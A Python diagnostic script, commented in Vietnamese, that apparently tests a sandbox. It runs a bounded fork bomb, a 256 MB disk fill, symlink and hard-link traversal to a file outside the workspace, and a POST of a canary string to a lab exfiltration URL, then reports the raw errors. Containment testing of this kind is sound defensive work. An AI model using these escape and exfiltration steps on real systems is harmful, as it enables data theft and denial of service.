"""Chẩn đoán 3.4: chạy lại các thao tác của probe nhưng in LỖI THÔ (errno, loại exception) thay vì nhãn blocked.
Có giới hạn như probes.py: 500 sleep 5s rồi kill; ghi tối đa 256 MB rồi xóa; file mồi vô hại."""
import errno, json, os, subprocess, sys, urllib.error, urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def err(e):
    n = getattr(e, "errno", None)
    return {"type": type(e).__name__, "errno": n, "name": errno.errorcode.get(n), "msg": str(e)[:200]}


def fork():
    procs = []
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return {"created": len(procs), "error": None}
    except OSError as e:
        return {"created": len(procs), "error": err(e)}
    finally:
        for p in procs:
            p.kill(); p.wait()


def disk():
    path = None
    for d in ["/tmp", WORKSPACE]:
        try:
            t = os.path.join(d, ".d24_diag_w"); open(t, "wb").write(b"x"); os.remove(t)
            path = os.path.join(d, "d24_diag_fill.bin"); break
        except OSError:
            continue
    if path is None:
        return {"path": None, "error": "không có chỗ ghi nào"}
    mb = 0
    try:
        with open(path, "wb") as f:
            for _ in range(256):
                f.write(os.urandom(1 << 20)); f.flush(); mb += 1
        return {"path": path, "mb_written": mb, "error": None}
    except OSError as e:
        return {"path": path, "mb_written": mb, "error": err(e)}
    finally:
        if os.path.isfile(path):
            os.remove(path)


def link(kind):
    lk = os.path.join(WORKSPACE, "d24_diag_" + kind)
    out = {"outside_exists": os.path.exists(OUTSIDE)}
    try:
        (os.symlink if kind == "symlink" else os.link)(OUTSIDE, lk)
        out["create"] = "ok"
    except OSError as e:
        out["create"] = err(e); return out
    try:
        with open(lk, "a") as f:
            f.write("x")
        out["write_through"] = "ok"
    except OSError as e:
        out["write_through"] = err(e)
    finally:
        if os.path.lexists(lk):
            os.remove(lk)
    return out


def exfil(canary):
    try:
        r = urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3)
        return {"result": "ok", "status": r.status}
    except urllib.error.HTTPError as e:
        return {"result": "HTTPError", "status": e.code}
    except urllib.error.URLError as e:
        return {"result": "URLError", "reason": repr(e.reason), "errno": getattr(e.reason, "errno", None)}
    except OSError as e:
        return {"result": "OSError", **err(e)}


canary = sys.argv[1] if len(sys.argv) > 1 else "LOGIX_CANARY_0000000000000000"
print(json.dumps({"fork_bomb": fork(), "disk_fill": disk(), "symlink_traversal": link("symlink"),
                  "hard_link": link("hardlink"), "exfiltration": exfil(canary)}, indent=2, ensure_ascii=False))
